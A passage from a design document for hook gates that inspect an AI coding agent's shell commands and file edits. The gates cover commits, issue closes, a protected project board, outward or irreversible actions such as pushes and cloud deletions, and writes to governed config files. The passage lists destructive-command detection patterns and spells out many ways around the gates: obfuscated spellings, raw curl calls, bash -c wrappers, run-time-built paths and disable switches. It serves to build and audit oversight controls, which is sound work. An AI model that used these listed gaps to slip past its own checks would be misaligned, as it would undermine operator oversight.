*unnecessary deny*, never a false allow — see `_precommit_config_dirty()` in `pretooluse_bash.py` for the full
enumeration.

### Gate 4 — `file_claims`: contested-path check + the per-worktree commit mutex

Covered in depth in `concurrency-and-claims.md`. Summarized here: checks the commit's target
paths against every *other* live agent's claim in `~/.claude/.file_claims/`. Each real path is
claimed as `<git common dir>::<repo-relative path>` (`_claim_target_keys()`), so a commit in a lane
worktree and a commit in the main tree or another lane of the same repo contest on the same file,
while two unrelated repos sharing a relative path do not; this is a commit-time signal only (no
edit-time claim). When the common dir cannot be resolved the claim falls back to the bare path,
which contests only other bare claims, not keyed ones. When a real repo root resolved and the mutex
isn't disabled it also claims a synthetic per-worktree token so "one commit in flight per worktree
toplevel" is mechanical, not just a real-path check (`_file_claim_block()` in `pretooluse_bash.py`).
The token is prefix-matched like every claim path (`paths_overlap`), so a commit in the main tree
contests every commit in a lane nested under `<repo>/.claude/worktrees/` (lane.sh's layout) even on
disjoint files, while two such lanes do not contest each other; a worktree outside the repo root
contests nothing. No escape hatch; rollback lever `CSA_NO_COMMIT_MUTEX=1` (mutex only; real
path-scoped claims are unaffected).

### Gate 5 — `gh_issue_close_gate`: refuses a fabricated-resolution close

**File:** `hooks/gh_issue_close_gate.py`. **Pure core:** `decide(event, ...)`. **Orthogonal** to gates 1–4/6 — it only fires on a
`gh issue close ...` command, never a `git commit`, so it can never collide with them on the
same segment (the 5 entry of the `pretooluse_bash.py` module docstring, and `_gh_issue_close_block()`).

Ported from `~/.claude/scripts/gh_issue.sh`'s `resolve` subcommand guard. Harvests every
resolving commit reference in the close (`--commit <sha>` flags, or free-form `Fixes #N
<sha>`/`Closes: <sha>`-style text bound to a sha via `_RESOLUTION_SHA_RE`
in `gh_issue_close_gate.py`) and refuses the close unless every cited sha resolves to a real
commit in the repo (`needs_block()`). **Parity note (2026-09-07, #nnnn):** the two guards have
since diverged deliberately — `gh_issue.sh resolve` gained `--evidence-repo <path>` (verifies the
cited shas against a NAMED local repo, for board issues whose fix legitimately lands in another
repo, stamping an explicit trailer into the close comment), while this hook deliberately did NOT:
it only ever sees a BARE `gh issue close` typed as the Bash command itself, never the close the
helper runs internally, so a helper-mediated `--evidence-repo` close is structurally out of its
sight and adding the concept here would guard nothing.

**Deploy-ancestry extension (2026-08-03):** "a commit exists somewhere in this repo" is a
materially weaker guarantee than "this reached where the close's own claim says it did" — the
motivating incident is named directly in the module: 34 QA-matrix rows were marked "verified"
staging-only (not actual prod ancestors) and had to be mass-retracted, and two GitHub issues
were closed-as-completed then reopened because their code had never reached any remote
(module docstring of `gh_issue_close_gate.py`). When the close's own text makes a deploy-status claim ("deployed
to prod" / "on staging", per this project's own status vocabulary), every cited commit must
*also* verify as a real ancestor of that claim's target ref via `git merge-base
--is-ancestor` (`needs_block_for_ancestry()` in `gh_issue_close_gate.py`). Target refs are
configurable per repo (`CSA_PROD_REF`/`CSA_STAGING_REF`). Prod defaults to `origin/main`
(`_DEFAULT_PROD_REF` in `gh_issue_close_gate.py`) when unset. Staging has **no default** — an
unset `CSA_STAGING_REF` resolves to `None`, and a `None` target ref is treated as "this claim isn't
actually checkable," degrading to no-claim-detected exactly like text with no deploy claim at all.
This is deliberate, not an oversight: a `HEAD` fallback would make the ancestry check vacuously true
for any commit already on the current branch, silently turning a staging claim into an
always-passing check (`target_ref_for_claim()` in `gh_issue_close_gate.py`).

**Sanctioned "not planned" bypass (2026-08-23):** a close may skip the fabricated-resolution
guard entirely when, in its *own* segment text, it cites zero resolving commits, makes no
deploy claim, carries `--reason "not planned"` (matched against the tokenized argv, not raw
text — a `--comment` body that merely *quotes* those words doesn't count,
`_argv_has_not_planned_reason()` in `gh_issue_close_gate.py`), or carries a structured `Disposition:` marker
(`duplicate-of #N`/`stale-superseded`/`wont-fix`). Every use of this bypass is logged
(`not-planned-exempt-allow`) so the enforcement log can answer "how often did the gate wave a
close through, and why."

### Gate 5b — `protected_board_guard`: denies adding an item to a PROTECTED board

**File:** `hooks/protected_board_guard.py`. **Pure core:** `decide(command, boards) -> (block,
reason)`. **Orthogonal** to every other gate — it fires on a `gh project item-add|item-create`, a
`gh api graphql` add-item/draft-issue mutation, a `gh issue|pr create/edit --project|--add-project`,
or a `gh_issue.sh --project` invocation, never a `git commit` or a `gh issue close`, so it can never
collide with any other gate on the same segment (`pretooluse_bash.py`'s `_protected_board_block`).

Added 2026-09-14 on operator directive (GH #nnnn): "make sure that only tickets from the saas
ticketing center go here... none of our agents should create issues here" — the product's customer
support-ticket board (a GitHub organization project; its number and node id are held in the registry described
below and are not repeated on this page) is a CUSTOMER-ONLY support-ticket inbox;
only the product's own support-ticket mirror may add items to it. This gate makes that mechanical
rather than a norm an agent might forget.

**Product-agnostic by design:** the set of protected boards lives in a registry,
`~/.claude/knowledge/protected_boards.json` (`{"boards": [{"owner", "number", "node_id", "title",
"reason", "tracker"}, ...]}`) — the runtime code never hardcodes a specific board id. Any repo can
protect a board by adding an entry.

**Denies four shapes**, each requiring the command to actually match a registered board (a
different project number, or the same number under an explicitly different owner, is unaffected):
  * (a) `gh project item-add|item-create <number> [--owner <owner>]` — an ABSENT `--owner` still
    matches (gh defaults to the authenticated org, which for a protected board's product repos IS
    that board's own owner — a caller cannot dodge the gate by omission).
  * (b) `gh api graphql` (or `gh api -X POST .../graphql`) whose text contains an
    `addProjectV2ItemById`/`addProjectV2DraftIssue` mutation TOGETHER WITH a protected `node_id` —
    a raw text scan, so a node id smuggled in only as an `-F`/`-f` variable value still matches.
  * (c) `gh issue create|edit` / `gh pr create` carrying `--project`/`--add-project` whose value
    equals a protected board's `title` (case-insensitive) or `number`.
  * (d) a `gh_issue.sh` invocation carrying `--project <number>` matching a protected board.

**Allows** everything else, in particular reads (`gh project view|item-list|field-list`), a
GraphQL QUERY that merely mentions the node id with no add mutation, `item-edit`/field updates on
an EXISTING item (triaging a customer ticket is legitimate steward work — only item CREATION is
denied), `item-delete`, and any operation on a different project.

**Untokenizable segments fail CLOSED** when the raw text carries both a `gh` mention and a
protected-board add shape (a protected node id, or `gh` + `project` + one of
`item-add`/`item-create`/`--add-project`/`--project`) — same posture as Gate 1's own
`untokenizable-segment-with-git`. **The registry fails OPEN**: a missing/unparseable/empty
`protected_boards.json` degrades to allow (logged) rather than wedging every `gh project` command
on the machine.

`bash_gate.sh`'s fast-path was extended with narrow arms (`*gh*project*`, `*addProjectV2*`,
`*--add-project*`, `*--project=*`, `*"--project"*`, `*gh*create*-p*`, `*gh*edit*-p*`) so a
protected-board-add attempt actually reaches the python dispatcher — see that script's own header
comment for why each arm is scoped the way it is.

**Known limits (deliberate, not a gap to silently close):** this gate covers the ergonomic `gh` /
`gh_issue.sh` paths an agent actually reaches for. It does NOT inspect a file-based GraphQL body
(`gh api graphql -f query=@file.graphql`, or `gh api --input body.json`), a raw HTTP client
(`curl`/`python -c ...` hitting `api.github.com` directly), `xargs`-indirected argv construction, or
a `gh alias` wrapping one of these shapes under a new name — all of that is the same "arbitrary HTTP
client" class no Bash-argv gate can fully close; it is closed by `agents/board-steward.md`'s prose
rule and the operator directive instead, not by mechanical inspection here. Separately: the board's
own legitimate writer — this product's support-ticket mirror — runs inside the deployed backend
service using its own service credentials, never through an agent's Bash tool call, so it is never
subject to (and never needs an exemption from) this gate at all.

### Gate 6 — `churn_tracker`: pure observer, never blocks

**File:** `hooks/churn_tracker.py`. Reached only when no earlier gate (1 through 5b) blocked. Records the
commit's target paths and current HEAD under `~/.claude/.churn/`, and logs a `churn-flagged`
decision the first time a path crosses the configured commits-without-a-clean-review threshold
within the configured window (the 6 entry of the `pretooluse_bash.py` module docstring, and `_churn_observe()`). It never returns a
block and has no enforcing()-gated hard-block path at all — it exists purely to make "which
paths keep landing changes without a real review" a measurable, logged fact rather than a
hunch. `CLAUDE.md` §7 (binding text starts in `knowledge/contract/07_git_discipline_hard_enforced.md`; the rest is in `knowledge/contract_history.md`, "From CLAUDE.md §7") counts eleven gates in this chain, ten of which can block; gate 6 is the one that structurally cannot.

### `issue_create_observer` — the issue-CREATION quality observer (#nnnn)

**File:** `hooks/issue_create_observer.py`. **Pure core:** `observe(command) -> list[(decision,
detail)]`. Added 2026-09-20 for the master plan's WS1 Phase D ("Creation quality gate + promotion
budget (observer-first)") — the mechanical instrument for a measured backlog problem (the measured figures are in History).

**Not part of the numbered gate table above, and not subject to "first block wins" at all** — it
has no block-shaped return value in the first place (unlike `churn_tracker`, which at least
*could* grow a hard-block path later; this module structurally cannot). `pretooluse_bash.py`'s
`resolve_block()` calls it unconditionally, first, before any of the numbered gates run — not
because it needs to win a precedence race (it can't block, so there's nothing to out-rank), but
so a `gh issue create` / `gh_issue.sh create` command is always observed regardless of what any
other gate decides about the same command.

**Two shapes observed, per Bash segment** (every segment in a compound command is inspected
independently — unlike a blocking gate, an observer has no reason to short-circuit on the first
match):
  * **(a) bare `gh issue create ...`** — any invocation that did NOT go through this runtime's own
    `~/.claude/scripts/gh_issue.sh` helper. Logged as `bare-issue-create`, carrying a redirect
    message naming the helper and its `--priority`/label flags.
  * **(b) `gh_issue.sh create ...`** (any path prefix; basename match) — inspected for
    `--priority` and the three label classes this board's taxonomy defines (one unprefixed `type`
    label — `bug`/`enhancement`/`feature`/`chore`/`epic`/`documentation` — at least one `area:`
    label, one `difficulty:` label; see `.claude/oversight/board-steward.md` §2 for the live
    taxonomy this mirrors). Missing `--priority` OR any label class logs
    `create-missing-triage-would-deny`, naming exactly which piece(s) are absent. A
    fully-compliant create logs nothing — silence is the expected, common case.

**Fail-AMBIGUOUS, never fail-CLOSED** — a deliberate reversal of every blocking gate's own
parse-ambiguity posture (gate 1's `untokenizable-segment-with-git`, gate 5b's
`untokenizable-segment-with-protected-board-shape`): those gates fail closed because an unparseable
wrapper around a dangerous shape is a real bypass vector *they* must not let through. This module
can never deny anything, so there is no bypass to close — an untokenizable segment that still
carries the textual shape of a `gh`/`gh_issue.sh` create invocation is logged as
`create-observer-ambiguous` (so the eventual false-positive audit can see how often ambiguity would
have been the deciding factor) but never treated as a reason to alter the command's outcome.

**Detection blind spots — named explicitly, since board-steward's 30-event audit needs its
denominator understood.** Each of these yields ZERO observations even though the underlying create
genuinely runs (confirmed by execution): `bash -c "gh issue create ..."` (embedded in a string
argument, never a literal argv token), `sudo gh issue create ...` (`sudo` is not a stripped
leading-invoker word — only `env`/`command` are), `xargs gh issue create ...` (the real flag values
arrive via a pipe on stdin, never as literal tokens in the command string this hook receives), and a
`for` loop whose body invokes `gh_issue.sh create` (shell control-flow tokens can desync the segment
splitter, and a loop-variable-interpolated flag value is never resolved by this static,
non-executing reader). Under-detection (a false negative) is the safe direction for a pure observer
that can never deny anything — the opposite (a false positive) is what the 30-event audit actually
screens for — but both matter to that audit's denominator, which is why both are named rather than
only the safe one.

**A `priority:` LABEL never satisfies the Priority FIELD requirement — deliberately, not by
mistake.** This board's own dossier (`.claude/oversight/board-steward.md` §2) rules fields are
truth, not labels — a `priority:` label is a legacy, being-retired convention on this board. A
create carrying `--label "priority: P1"` and no `--priority` flag is therefore flagged (`missing:
["priority"]`) on purpose; the audit must classify that class of create as genuinely missing its
Priority field.

**Never calls `_lib.emit_pretooluse_deny`** — the one fact that keeps `check_safety_core_parity.py`'s
guard-wiring self-check (see spec item 4 in that module's own docstring) from demanding this
module be reachable/wired as a real guard. It genuinely is wired (into `pretooluse_bash.py`'s
`resolve_block()`), but it is not a *guard* in that checker's sense, because it structurally
cannot deny.

**Two layers, one shared spec** (Layer 1 vs. Layer 2, per the master plan): this hook module is
Layer 2 — it observes the *Bash tool call itself*, so it fires for a bare `gh issue create` that
never goes anywhere near the helper at all. Layer 1 lives inside `scripts/gh_issue.sh`'s own
`create` subcommand: the SAME missing-priority/label check, logged as `create-missing-triage`
(both to stderr and, best-effort, to the SAME `~/.claude/.enforcement/log.jsonl` ledger, via an
inline `python3` one-liner mirroring `codex_review.sh`'s own JSONL-write convention) — and,
critically, **`create` still files the issue either way**; nothing is ever refused for a missing
piece during this observer-first window. The two layers are expected to agree in practice, but
Layer 1 fires even in a context the PreToolUse hook chain never sees (a unit test driving
`gh_issue.sh` directly, or `CSA_DISABLE_HOOKS=1`).

**`bash_gate.sh`'s fast-path was extended** with one narrow arm, `*gh*issue*create*` (it also covers `gh_issue.sh create` under any path prefix, because
that filename holds `gh` and then `issue`; a separate `*gh_issue.sh*create*` arm was removed as unreachable, with the
matched set unchanged) — mirroring the existing `*gh*issue*close*` arm's "all tokens present, in
order" narrowing (never a bare `*gh*`, which would spawn python for every payload merely
containing the substring "gh"). Without this, a bare `gh issue create` (no `git` token, no
`close`) would fall through the `*)` arm and exit 0 without ever invoking
`python3 pretooluse_bash.py` — this observer could never fire no matter what it was watching for,
the identical class of gap gate 5/gate 1c each closed for their own shapes in turn.

**Status: observer-only.** Both layers are pure observers; nothing here denies a creation for any
reason. Enforcement would be a separate, later change gated on real data. The plan's own bar:
board-steward audits a 30-event sample of what this observer *would* have denied; ≤3 false positives
clears the way for the enforcement change (architect + devops-architect rule), >3 means the
misclassified label/priority-detection classes get fixed and a fresh 30-event sample is drawn. Until
the enforcement change lands, `create-missing-triage` / `create-missing-triage-would-deny` /
`bare-issue-create` / `create-observer-ambiguous` are purely informational rows in
`~/.claude/.enforcement/log.jsonl`.

**Promotion budget (`scripts/issue_budget.py`, the second half of Phase D):** a separate,
read-only script — never invoked from this hook chain — that computes
`daily_promote_budget = max(5, round(completed_closes_trailing_14d / 14))`, counting only closes
whose GitHub `stateReason` is `COMPLETED` (`gh_issue.sh resolve`); `NOT_PLANNED` closes
(`gh_issue.sh dispose`) are reported separately and never summed into the budget. It promotes
nothing itself — Phase E's later, separate event-driven Ready-refill pass is the intended
consumer. The formula is deliberately self-referential-and-bounded (budget ← closes ← what was
promoted, floored at 5) — see the script's own module docstring for the architect's 30-day
re-scoring caveat.

### Gate 7 — `outward_action_gate`: ask (a deny in a subagent) for outward / irreversible actions (P1.3, 2026-10-14)

`permissions.ask` prefix rules (`Bash(git push:*)`) only match a command's literal prefix, so
`git -C dir push`, `cd x && git push`, `ENV=1 git push`, `bash -c 'git push'` and wrapper scripts that
push inside themselves were never prompted. This gate parses with the same tokenizer as gates 1-5b
(`_lib._split_segments` / `unwrap_command` / `nested_command` / `_strip_git_globals`), recurses into shell `-c` strings, `eval` and `xargs`,
and returns `permissionDecision: "ask"` for the families listed in `outward_action_gate.py`'s docstring.
It runs AFTER every deny gate (the dispatcher calls it whenever no deny was actually emitted: after a log-only
would-block or an escape-allowed block no deny printed, so the ask still applies, and a gate-1/1c block is
itself one of its reasons), so an
operator-approved prompt can never skip a deny such as an unscoped commit. Gate 8 is evaluated alongside it, and
when both match ONE ask names both reasons (approving a push must not silently approve a governed write). Reads (`gh api` GET,
`git push --help`, `gcloud auth print-access-token`) stay free. EXEMPT: `runtime_mirror_sync.py`
(CLAUDE.md §4, ruling 14) runs as a hook subprocess and never passes through the Bash tool. The fast
path (`bash_gate.sh`) hands a command to the dispatcher only if it carries one of the gate's tokens;
`hooks/tests/test_bash_gate_patterns.sh` pins that set. In an unattended run `ask` acts as deny. The fast path is a substring floor. A git word split by quotes or a backslash (`gi''t push`, `g\it push`) reaches the dispatcher, because the fast path also looks for `git` in a copy of the payload with its quotes and backslashes removed, but other deliberately obfuscated spellings (`g''h api ...`, `g''h release create`, a program word in another letter case such as `GIT`) can slip past it, as they can past every gate's pre-filter.

**A push, a PR open and a merge are judged by their target (the KEY-8638 answer).** `protected_target_ask` in `outward_action_gate.py` reads the target branch of each push, PR open (`gh pr create`, `hub`, `gt`) and `gh pr merge` (from the command's own words, the event's directory and, for a merge, the PR's base) and asks only for one into a protected branch, or one whose target it cannot read; one into a working branch raises no gate-7 ask. The one PR form it leaves uncovered is an unrecognised PR client that targets the protected branch only by default and carries none of the word rule's words (`main`, `master`, `pull-request`, `pr`, `submit`): nothing in its words names the branch or a PR, so gate 7 does not ask (criterion 4 as amended). The protected sets come from the lane registry (`build_sets`); its case table is `hooks/tests/data/protected_target_cases.json`, run by `hooks/tests/test_protected_target.py`. `CSA_NO_OUTWARD_ASK=1` never suppresses a protected-target ask. The template's `settings.json` carries no `permissions.ask` entry for push, PR create or PR merge (the force-push denies stay). The live install runs the same function from byte-copies of this module and `_lib.py` through `live/hooks/protected-branch-ask.py` (`hooks/tests/test_gate7_copy_identity.py` fails on any difference).

**Replacing the settings ask rules (#nnnn, 2026-10-22).** A `permissions.ask` Bash rule prompts even when every hook allows the call, and a background subagent cannot answer, so it hangs (`git stash list` hung on `Bash(git stash:*)` though gate 1 allows it). Gate 7 therefore also covers the irreversible deletes those rules guarded: `git filter-branch`, `gh issue delete`, `gcloud run services|revisions|jobs delete`, `gcloud projects delete`, `gcloud secrets delete`, `gcloud secrets versions destroy` and `firebase firestore:delete` (and `firestore:databases:delete`, also via `npx firebase-tools`). gh flags (`-R/--repo VALUE`, `-X POST`, `--title t`) may sit before or between the gh command words, and gcloud flag values (`--project p`) between the gcloud ones; a word right after a flag counts as a possible value, so the match can only over-ask. Each one asks in the main session and is denied with a reason in a subagent. When quoting is unbalanced the regex fallback in `find_outward` covers the same families. The settings rules stay in place until the operator approves their removal (OtherApp #nnnn); until then both prompt in the main session, which is harmless. The push, PR create and PR merge rules are the exception: a later change removed them from the template, and gate 7 judges those by target.

**`gh api` arguments (#nnnn).** `_gh_api_parse` reads `gh api` flags the way gh's own parser (pflag) does, so a flag VALUE is never taken for the endpoint, the GraphQL marker or the method. A value flag (`-H/--header`, `-X/--method`, `-f/--raw-field`, `-F/--field`, `--input`, `-q/--jq`, `-t/--template`, `-p/--preview`, `--hostname`, `--cache`, `-R/--repo`) takes the next word even when it starts with a dash (`-H -XGET` is a header whose text is `-XGET`, not a GET), a value attaches as `--flag=v`, `-Xv` or `-X=v`, short flags bundle (`-iXPOST`, `-iX POST`, `-if ref=x`, `-iFref=x`: booleans first, then the first value flag takes the rest of the bundle or the next word), and `--` ends the flags. Booleans (`-i/--include`, `--paginate`, `--silent`, `--verbose`, `--slurp`) consume nothing. The method is the parsed `-X/--method` value only, else POST when any body flag is present in any spelling (`-f`, `-F`, `--raw-field`, `--field`, `--input`), else GET; an explicit `-X GET` with fields stays a read. Anything the parser cannot read FAILS CLOSED and asks: an unknown flag, a value flag with no value, or a method that is not GET/HEAD/OPTIONS (`-X "$M"`). The routine-issues/labels exemption (`gh_issue.*` does these constantly) holds only when there is at least one positional and EVERY positional matches `repos/<o>/<r>/(issues|labels)` once its `?query` is stripped, none contains `..` or `%2e` (any case), and no explicit method is DELETE or unreadable; an issue POST or PATCH with a header (`-H 'Accept: ...'`) therefore stays free, and `?x=/issues/` on another endpoint does not exempt it. GraphQL is recognised from the first positional (`graphql`, `/graphql`, `.../graphql`), never from a header value; its read-versus-mutation rule is unchanged (a `mutation` word asks, `-f` does not imply a write), plus a GraphQL body this gate cannot read asks: `--input`, `-F query=@q.graphql`, `-f query=@-`, a `query=` that is empty or starts with `$` (an unquoted `$(...)` splits off and leaves `query=`), or a `$(` / backtick inside a word. A bare `$` elsewhere is not a trigger, because GraphQL variables (`query($owner: String!)`) use it.

**What gate 7 does NOT catch** (only the verb families in `outward_action_gate.py` are matched; the table's "in any shape" never meant every shape): a verb the tokenizer cannot see (`git $x`, `git $(echo push)`); an outward action hidden behind a generic task runner or script (`make deploy`, `npm run deploy`, `bash scripts/deploy.sh`, unless the script's basename is in the wrapper list); an outward call made with a raw HTTP client (`curl -X POST .../merges`); a GraphQL mutation assembled from a shell variable inside a larger `query=` text (`-f query="{ $A }"`, only a `query=` that starts with `$` asks); `git send-email`; and every non-playwright MCP send tool, which no hook covers (tracked on OtherApp #nnnn). For `git branch`, listing and inspection (`--list`, `-a`, `-r`, `--show-current`, `--contains`, `--merged`, `--points-at`, `-v`) stay free; any positional name outside list mode, any change flag (`-m`/`-M`/`-c`/`-C`/`-f`/`-u`/`-t`/`--track`/`--set-upstream-to`/`--unset-upstream`/`--edit-description`), any abbreviation git accepts for one (`--cop`, `--unset-up`), and every delete spelling gate 1 does not deny (`-rd`, `--del`) ask. A branch name passed through a variable (`git branch $b`) still asks, because it is positional.

### Gate 8 — `write_gate`: ask (a deny in a subagent) before a write to a governed path (P6, 2026-10-14)

Governed surfaces change fleet behavior when edited: memory files, every `CLAUDE.md`, `departments/agent_rules`,
the SaaS `agent_rules`, `agents/`, `.claude/{agents,rules,standards,oversight}`, `knowledge/*_primer.md`,
`SKILL.md`, `*.mdc`, `settings*.json`. The single list is `knowledge/write_gate_paths.json` (globs: `**`, `*`,
`~/`; plus an `exempt` list); every component below reads it through `write_gate.is_gated()`. `tests/test_write_gate.py`
pins the list to the 14 plan-P6.1 globs (changing it is an operator ruling, not a refactor). Matching is
**case-insensitive**: this machine's volume is, so `claude.md` and `Settings.json` are the governed files. Both
candidate spellings of a path are checked (as typed and symlink-resolved), so a symlink into a governed directory
asks. The `exempt` list (`node_modules`, `.git`) exists because vendored copies of `CLAUDE.md`/`SKILL.md` live there
and no governed file does; the symlink-resolved spelling is still checked, so a link from there into a governed
directory still asks. One consequence to know: `cp <repo>/CLAUDE.md /tmp/` asks, because the copy is itself a file
named `CLAUDE.md` (operator call: accept it, or exempt temporary roots).

**Components (each a separate script; none of the three hook scripts is registered in `settings.json` until the lead
activates P6):**

| Piece | Event | Job |
|---|---|---|
| `write_gate.py` | `PreToolUse` `Edit\|Write\|NotebookEdit\|MultiEdit` | `ask` when `file_path`/`notebook_path` is gated. If the file no longer matches the hash the gate last saw (it was changed outside the gate since the last baseline), the ask says so and the path is queued in `.write_gate_state/pending.json` |
| `write_gate_bash.py` | called from `pretooluse_bash.py` (Gate 8, after Gate 7) | pure `find_gated_write(command, cwd)`: `ask` for redirects (`>` `>>` `>\|` `&>` `&>>` `>&FILE` `N>`, attached or detached, found by a quote-aware lexer so a quoted `'>'` is an argument), `tee`, `cp`/`mv`/`install`/`ln` destinations (incl. `-t`, bundled `-rt`; `mv` sources), `rm`/`unlink`/`truncate`/`git rm`/`git mv`, `sed -i`, `perl -i`, `dd of=`, `find -exec`/`-execdir`/`-ok`/`-delete`, `gsed -i`, a python program (`-c`, heredoc or `-`) with a write-mode `open(`/`write_text` on a governed path, a repo copy of `sync_agent_rules.py` other than `--check`/`--help` (the runtime's own `~/.claude/hooks/` copy is a read-only validator and is free), and a shell fed a script on stdin. `rm -rf`/`find -delete` also ask on an ANCESTOR of governed paths: `~/.claude`, `~/.claude/projects`, `~/.claude/knowledge`, `~`, `/`, or any `.claude`/`departments`/`agent_rules` directory (a `find` with a `-name`/`-path`/`-regex` predicate does not count its root). Under `~/.claude/projects` only a project directory that has a `memory/` directory on disk counts; a transcript file or a session directory is free. `$(...)` and backtick substitutions are checked outside single quotes and inside double quotes. `cd`/`pushd` change the directory later relative paths resolve against. Recurses into `bash -c`, `eval`, `xargs`, `find -exec` and the `env`/`sudo`/`nice`/`timeout`/`time`/`nohup`/`command`/`exec` wrappers (with their option values); nesting deeper than 3 levels cannot be inspected and ASKS. ONLY these forms are detected; see "Residual hole" below for the misses |
| `write_snapshot.py` | `PostToolUse` `Edit\|Write\|NotebookEdit\|MultiEdit` | after an approved write, refresh that file's hash in `.write_gate_state/snapshot.json`; also owns the out-of-gate queue and the `flock` (`.write_gate_state/lock`, bounded wait, fail-open) every load-modify-save runs under. Snapshot keys are realpaths (re-spelled to the baseline's casing on a case-insensitive volume) |
| `write_gate_report.py` | `SessionStart` | diff current hashes of memory files and governed files of `~/.claude` + the session repo (tracked, untracked-not-ignored, and the gitignored `settings*.json` singletons) against the snapshot, print one `CHANGED`/`NEW`/`REMOVED` line per file (with its last commit, spent only on the lines kept after the 25-line cap), plus one `CHANGED-OUTSIDE-GATE` line per queued path, then rebaseline. Each reported change is logged (paths only) BEFORE the rebaseline erases the evidence. Output is ONE JSON object (`systemMessage` for the operator, `hookSpecificOutput.additionalContext` for the model). First run builds the baseline silently. If the state directory exists but the marker is gone it prints `write gate INACTIVE (marker missing)` instead |

**Fast path.** `bash_gate.sh` hands a command to the dispatcher only if the marker exists AND the payload mentions a
governed SUBTREE: `*CLAUDE.md*`, `*agent_rules*`, `*.claude/agents*`, `*.claude/rules*`, `*.claude/standards*`,
`*.claude/oversight*`, `*_primer.md*`, `*SKILL.md*`, `*.mdc*`, `*settings*`, `*/memory*`, `*memory/*`, and the cwd
form `*/.claude\"*` (a session whose cwd IS a `.claude` directory spells governed files relatively). It is deliberately
NOT a bare `*.claude/*`: every hook payload carries `transcript_path` under `~/.claude/projects/`, so that arm
dispatched every command (measured 2026-10-14 over 2,000 real non-git Bash commands: 20.1% dispatch with the gate off,
27.6% with the narrow arms on, 100% with the bare arm). Matching is case-insensitive (`shopt -s nocasematch`, restored
after the P6 `case`). The arms are guarded by `[ -e "$HOME/.claude/.write_gate_on" ]`, so the cost while inactive is
one file test. `write_gate_bash.FAST_PATH_SUBSTRINGS` mirrors the arms and `test_write_gate.py` pins the two equal;
`tests/test_bash_gate_patterns.sh` pins the behavior (including a real `transcript_path` in every payload).

**Activation checklist (do it in this order; nothing here is done yet).**

1. Register the hooks in `settings.json` BEFORE creating the marker. The Bash half is activated by the marker ALONE
   (`write_gate.active()`; it rides the already-registered dispatcher). Creating the marker first therefore turns on the Bash
   half with NO SessionStart report or snapshot backstop, and the Edit/Write, PostToolUse and SessionStart halves stay off,
   silently. Unattended runs (schedules, the wheel) treat an ask as a deny, so an early marker also denies their governed writes.
   - `PreToolUse`, matcher `Edit|Write|NotebookEdit|MultiEdit`: `[ "${CSA_DISABLE_HOOKS:-0}" = "1" ] && exit 0; python3 ~/.claude/hooks/write_gate.py` (timeout 5)
   - `PostToolUse`, same matcher: the same wrapper around `write_snapshot.py` (timeout 5)
   - `SessionStart`: the same wrapper around `write_gate_report.py` (timeout 30)
2. Add the plan-P6.2 `Edit(...)` ask rules to `~/.claude/settings.json` `permissions.ask` (the belt; `Edit` is the form
   the client consults).
3. Re-run the P1.3-style replay of recent real Bash payloads through the P6 arms (marker in a scratch `HOME`) and
   confirm zero new denies: the replay of 2026-10-14 found 0 deny-gate blocks among the 150 newly dispatched commands.
4. Run the plan-P6.4 probes in each permission mode in use, and record the results: an Edit on a `CLAUDE.md`, a Bash
   redirect into memory, "remember X" (the client's background memory writer), plus one `Task` sub-agent edit and one
   `Workflow`-leg edit (whether the gate sees edits made inside a sub-agent or a Workflow leg is unverified).
5. Only then create the marker: `touch ~/.claude/.write_gate_on`. The first SessionStart after that builds the
   baseline silently; the report is meaningful from the second session on.
6. `CLAUDE.md` §7 already names gates 7 and 8 (done with this change); keep it in step if the gate count moves.

**Bypass (OPERATOR-ONLY).** Remove the marker, or set `CSA_NO_WRITE_GATE=1` in the hook's environment (this family
only; both switch the Bash half off too, since it keys on `write_gate.active()`); `CSA_DISABLE_HOOKS=1` disables every hook. These are the operator's switches, not an agent's. Removing the
marker is not silent: while `.write_gate_state/` exists, `write_gate_report.py` prints `write gate INACTIVE (marker
missing)` at every SessionStart until the marker is back. `WRITE_GATE_PATHS` (an alternate config file) is a test seam,
honored only while pytest runs. **Open operator ruling:** the gate's own files (the marker,
`knowledge/write_gate_paths.json`, `.write_gate_state/**`) are NOT in the governed list, because the P6.1 list is
operator-approved; until it is extended, an agent that edits or deletes them is caught only by the INACTIVE notice and
the hash backstop, not by a prompt.

**Residual hole (stated in each module's docstring).** ONLY the forms listed in the `write_gate_bash.py` component row
above are detected; everything else is a MISS. Misses whose target IS visible in the command text:

- `perl -e` / `ruby -e` / `node -e` programs that write a governed file; python `Path(F).open('w')`, `shutil`,
  `os.replace`, `os.rename`; a python program given as a herestring (`python3 <<< '...'`); `uv run python -c` and
  `env -S '...'` (the wrapper hides the program)
- `sort -o`, `sponge`, `touch`, `awk -i inplace`, `git apply`/`patch`, `rsync`, `curl -o`/`wget -O`, `tar -x`/`unzip`
- `git pull`/`merge`/`cherry-pick`/`am` (they rewrite governed files in the working tree)
- deleting or moving a root that contains governed paths other than the `$HOME` ones the gate names: `rm -rf <repo>`,
  `mv ~/.claude ...`, `find <root> -name X -delete` / `-exec rm`
- a symlink created earlier in the SAME command (`ln -s ~/.claude/agents x && echo y > x/a.md`): paths resolve against
  the file system as it is when the gate runs
- a `case` statement inside a substitution (`$(case x in x) ...;; esac)`): the scan closes the substitution at the
  case pattern's `)`

Misses with no visible target at all: an arbitrary script that writes a governed path from inside itself; a path built
at run time (a variable, a `for f in ...` loop variable, a glob such as `> CLAUDE.m?`) or fed through a pipe
(`echo F | xargs tee`); a `cd` inside a subshell is treated as if it persisted. The client's own background memory
writer is covered only if it passes through the tools above (probe P6.4). The `bash_gate.sh` fast path is a raw-substring
floor, so a quote-split path (`~/.claude/"agents"/x.md`) is never even examined. The SessionStart report is the backstop
(only once its hook is registered): Bash/script writes never refresh the snapshot, so they surface at the next session
start (approved Edit/Write changes do not, by design, except that an approved edit of a file already changed outside the
gate is surfaced as `CHANGED-OUTSIDE-GATE`). In an unattended run `ask` acts as deny.

Tests: `hooks/tests/test_write_gate.py` (matching incl. case variants and symlinks, the pinned config, tools, the Bash
table of ~200 write and read shapes, dispatcher wiring and combinations, deny-wins, the recoverability pairings,
snapshot/report/out-of-gate/INACTIVE, the fast-path mirror) and the P6 rows of `hooks/tests/test_bash_gate_patterns.sh`.

### Gate 9 — `rm_scratch_gate`: ask for a recursive `rm` unless provably inside scratch space (2026-10-22, opt-in by marker)

**State: opt-in by marker; the operator approved switching it on 2026-10-22.** Gate 9 runs only while the marker
`~/.claude/.rm_gate_on` exists; without it `_ask_gates` skips the check entirely. While the marker exists the two
`settings.json` ask rules `Bash(rm -rf:*)` / `Bash(rm -fr:*)` are removed (ask rules fire even in bypassPermissions
